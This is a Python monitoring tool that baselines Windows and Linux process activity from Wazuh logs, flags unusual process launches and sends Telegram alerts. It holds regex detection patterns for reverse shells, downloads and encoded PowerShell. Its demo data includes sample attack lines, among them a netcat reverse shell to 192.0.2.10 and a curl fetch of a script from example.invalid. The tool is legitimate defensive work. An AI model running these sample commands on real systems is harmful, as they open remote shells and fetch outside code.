#!/usr/bin/env python3
"""Living-off-the-land monitor: learn normal process activity, then flag departures.

  python3 lotl_monitor.py demo
  python3 lotl_monitor.py train  FILE    # Wazuh JSON lines known to be clean
  python3 lotl_monitor.py detect FILE    # Wazuh JSON lines to check
  python3 lotl_monitor.py watch  FILE    # alert on new events as they arrive
  python3 lotl_monitor.py telegram-test  # check the settings in telegram.json
"""
import json, os, random, re, sys, time
import urllib.parse, urllib.request
from datetime import datetime, timedelta

BASELINE = "baseline.json"
THRESHOLD = 4
RISKY_ARGS = {
    "encoded PowerShell": r"powershell.*\s-e(nc|ncodedcommand)?\s",
    "hidden window": r"-w(indowstyle)?\s+hidden",
    "download": r"downloadstring|invoke-webrequest|certutil.*urlcache|bitsadmin.*/transfer",
    "remote execution": r"wmic.*/node:|invoke-command.*-computername",
    "new scheduled task": r"schtasks.*/create",
    "reverse shell": r"/dev/tcp/|\b(nc|ncat)\b.*\s-[a-z]*e\s",
    "web fetch": r"\b(curl|wget)\b.*https?://",
    "base64 decode": r"base64\s+(-d|--decode)",
}


def name(path):
    return path.replace("/", "\\").split("\\")[-1].lower()


def parse(line, running):
    """Return one process event, or None. running maps (host, pid) -> program."""
    try:
        raw = json.loads(line)
        host, data = raw["agent"]["name"], raw["data"]
        if "win" in data:  # Windows Sysmon
            d = data["win"]["eventdata"]
            user, parent = d["user"], name(d["parentImage"])
            process, cmd = name(d["image"]), d.get("commandLine", "")
        else:  # Linux auditd
            d = data["audit"]
            args = d["execve"]
            cmd = " ".join(args[k] for k in sorted(args, key=lambda k: int(k[1:])))
            user, process = "uid" + d["auid"], name(d["exe"])
            parent = running.get((host, d["ppid"]), "unknown")
            running[(host, d["pid"])] = process
        return {"time": raw["timestamp"], "host": host, "user": user.lower(),
                "parent": parent, "process": process, "cmd": cmd}
    except (ValueError, KeyError, TypeError):
        return None  # not a process creation event


def read_events(path):
    running = {}
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            e = parse(line, running)
            if e:
                yield e


def features(e):
    return {
        "pairs": f"{e['host']}|{e['parent']}>{e['process']}",
        "programs": f"{e['user']}|{e['process']}",
        "hours": f"{e['user']}|{int(e['time'][11:13])}",
    }


def train(path):
    seen = {"pairs": set(), "programs": set(), "hours": set()}
    count = 0
    for e in read_events(path):
        count += 1
        for key, value in features(e).items():
            seen[key].add(value)
    if not count:
        sys.exit("No process creation events found, baseline not saved.")
    with open(BASELINE, "w") as f:
        json.dump({k: sorted(v) for k, v in seen.items()}, f)
    print(f"Learned normal behaviour from {count} events -> {BASELINE}")


def score(e, base):
    total, reasons = 0, []
    checks = [("pairs", 3, "new parent>child on this host"),
              ("programs", 2, "user never ran this program"),
              ("hours", 1, "unusual hour for this user")]
    current = features(e)
    for key, points, reason in checks:
        if current[key] not in base[key] and not (key == "pairs" and e["parent"] == "unknown"):
            total += points
            reasons.append(reason)
    for label, pattern in RISKY_ARGS.items():
        if re.search(pattern, e["cmd"], re.IGNORECASE):
            total += 3
            reasons.append(label)
    return total, reasons


def send_telegram(text):
    """Send text using telegram.json. Never let a network problem stop monitoring."""
    try:
        with open("telegram.json") as f:
            cfg = json.load(f)
        url = f"https://api.telegram.org/bot{cfg['token']}/sendMessage"
        data = urllib.parse.urlencode({"chat_id": cfg["chat_id"], "text": text[:4000]})
        urllib.request.urlopen(url, data.encode(), timeout=10).close()
        return True
    except FileNotFoundError:
        print("  Telegram not set up: telegram.json not found")
    except (OSError, ValueError, KeyError, TypeError) as err:
        print(f"  Telegram failed: {err}")  # the error text does not include the token
    return False


def load_baseline():
    try:
        with open(BASELINE) as f:
            return {k: set(v) for k, v in json.load(f).items()}
    except FileNotFoundError:
        sys.exit("Run 'train' first.")


def report(e, base, notify=False):
    total, reasons = score(e, base)
    if total < THRESHOLD:
        return False
    level = "HIGH" if total >= 7 else "MEDIUM"
    print(f"\n[{level} {total}] {e['time']} {e['host']} {e['user']}")
    print(f"  {e['parent']} > {e['process']}: {e['cmd'][:150]}")
    print(f"  why: {', '.join(reasons)}", flush=True)
    if notify:
        cmd = re.sub(r"(?i)(password|passwd|token|secret)([=: ]+)\S+", r"\1\2***", e["cmd"])
        send_telegram(f"[{level} {total}] {e['host']} {e['user']}\n{e['time']}\n"
                      f"{e['parent']} > {e['process']}\n{cmd[:500]}\nWhy: {', '.join(reasons)}")
    return True


def detect(path):
    base = load_baseline()
    results = [report(e, base) for e in read_events(path)]
    print(f"\n{sum(results)} suspicious out of {len(results)} events")


def watch(path):
    base = load_baseline()
    running, partial = {}, ""
    f = open(path, encoding="utf-8", errors="replace")
    for line in f:  # old events: only remember parents, no alerts
        parse(line, running)
    print(f"Watching {path} (Ctrl+C to stop)", flush=True)
    while True:
        chunk = f.readline()
        if chunk:
            partial += chunk
            if partial.endswith("\n"):
                e = parse(partial, running)
                partial = ""
                if e:
                    report(e, base, notify=True)
            continue
        time.sleep(1)
        try:  # Wazuh starts a new file each day
            now = os.stat(path)
        except FileNotFoundError:
            continue
        if now.st_ino != os.fstat(f.fileno()).st_ino or now.st_size < f.tell():
            f.close()
            f = open(path, encoding="utf-8", errors="replace")
            partial = ""


def event(when, host, user, parent, process, cmd):
    return {"timestamp": when.strftime("%Y-%m-%dT%H:%M:%S.000+0000"),
            "agent": {"name": host},
            "data": {"win": {"eventdata": {
                "user": user, "parentImage": parent,
                "image": process, "commandLine": cmd}}}}


def linux_event(when, pid, ppid, exe, cmd):
    return {"timestamp": when.strftime("%Y-%m-%dT%H:%M:%S.000+0000"),
            "agent": {"name": "kali"},
            "data": {"audit": {
                "auid": "1000", "pid": str(pid), "ppid": str(ppid), "exe": exe,
                "execve": {f"a{i}": a for i, a in enumerate(cmd.split(" "))}}}}


def simulate():
    random.seed(1)
    normal = [
        ("PC-FINANCE", "amaka", "explorer.exe", "winword.exe", "winword.exe report.docx"),
        ("PC-FINANCE", "amaka", "explorer.exe", "chrome.exe", "chrome.exe"),
        ("PC-FINANCE", "amaka", "explorer.exe", "outlook.exe", "outlook.exe"),
        ("SRV-ADMIN", "tunde", "explorer.exe", "powershell.exe", "powershell.exe Get-Service"),
        ("SRV-ADMIN", "tunde", "powershell.exe", "schtasks.exe", "schtasks.exe /query"),
    ]
    day = datetime(2026, 12, 1)

    def ordinary():
        when = day + timedelta(days=random.randrange(14),
                               hours=random.randrange(8, 18),
                               minutes=random.randrange(60))
        return event(when, *random.choice(normal))

    night = datetime(2026, 12, 16, 2, 10)
    attacks = [
        ("PC-FINANCE", "amaka", "winword.exe", "powershell.exe",
         "powershell.exe -w hidden -enc SIMULATEDPAYLOAD"),
        ("PC-FINANCE", "amaka", "powershell.exe", "certutil.exe",
         "certutil.exe -urlcache -f http://example.invalid/a.txt a.txt"),
        ("PC-FINANCE", "amaka", "powershell.exe", "wmic.exe",
         "wmic.exe /node:SRV-ADMIN process call create calc.exe"),
    ]
    files = {
        "sim_normal.json": [ordinary() for _ in range(1000)],
        "sim_test.json": [ordinary() for _ in range(20)] + [
            event(night + timedelta(minutes=i), *a) for i, a in enumerate(attacks)],
    }
    shell = linux_event(day + timedelta(hours=9), 100, 1, "/usr/bin/bash", "bash")
    usual = ["/usr/bin/ls -la", "/usr/bin/cat notes.txt", "/usr/bin/grep error app.log"]
    files["sim_normal.json"] += [shell] + [
        linux_event(day + timedelta(days=i % 14, hours=8 + i % 10), 200 + i, 100,
                    usual[i % 3].split()[0], usual[i % 3]) for i in range(300)]
    bad = ["/usr/bin/curl http://example.invalid/x.sh -o /tmp/x.sh",
           "/usr/bin/nc 192.0.2.10 4444 -e /bin/sh"]
    files["sim_test.json"] += [shell] + [
        linux_event(night + timedelta(minutes=5 + i), 900 + i, 100, c.split()[0], c)
        for i, c in enumerate(bad)]
    for filename, events in files.items():
        with open(filename, "w") as f:
            f.writelines(json.dumps(x) + "\n" for x in events)


if __name__ == "__main__":
    args = sys.argv[1:]
    if args == ["telegram-test"]:
        print("Sent." if send_telegram("LOTL monitor test message") else "Not sent.")
    elif args == ["demo"]:
        BASELINE = "demo_baseline.json"  # never overwrite the real baseline
        simulate()
        train("sim_normal.json")
        detect("sim_test.json")
    elif len(args) == 2 and args[0] in ("train", "detect", "watch"):
        try:
            {"train": train, "detect": detect, "watch": watch}[args[0]](args[1])
        except KeyboardInterrupt:
            print("\nStopped.")
    else:
        print(__doc__)
